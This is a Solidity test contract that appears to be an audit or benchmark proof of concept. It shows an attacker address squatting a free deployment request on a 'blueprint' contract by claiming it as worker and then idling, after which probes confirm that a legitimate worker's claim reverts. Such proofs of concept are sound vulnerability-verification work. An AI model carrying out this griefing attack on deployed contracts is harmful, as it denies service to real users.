// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_213_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);
        _attacker(attacker);

        // Victim 1 creates a free deployment request (dummy worker, no fee)
        bytes32 p1 = bytes32(uint256(0x1001));
        bytes32 r1 = _createReq(p1, address(0x1111));

        // Probe before: a legitimate worker claims request1
        address worker2 = address(0x2222);
        vm.prank(worker2);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p1, r1)
        );
        assertTrue(okBefore, "before probe should succeed");

        // Victim 2 creates a fresh free deployment request
        bytes32 p2 = bytes32(uint256(0x1002));
        bytes32 r2 = _createReq(p2, address(0x3333));

        // Attacker squats request2 by becoming its assigned worker and doing nothing
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(p2, r2);

        // Probe after: a fresh legitimate worker cannot claim request2
        address worker3 = address(0x4444);
        vm.prank(worker3);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p2, r2)
        );
        assertFalse(okAfter, "after probe should revert due to squatting");
    }

    function _createReq(bytes32 pid, address user) private returns (bytes32) {
        vm.prank(user);
        return blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "server");
    }
}
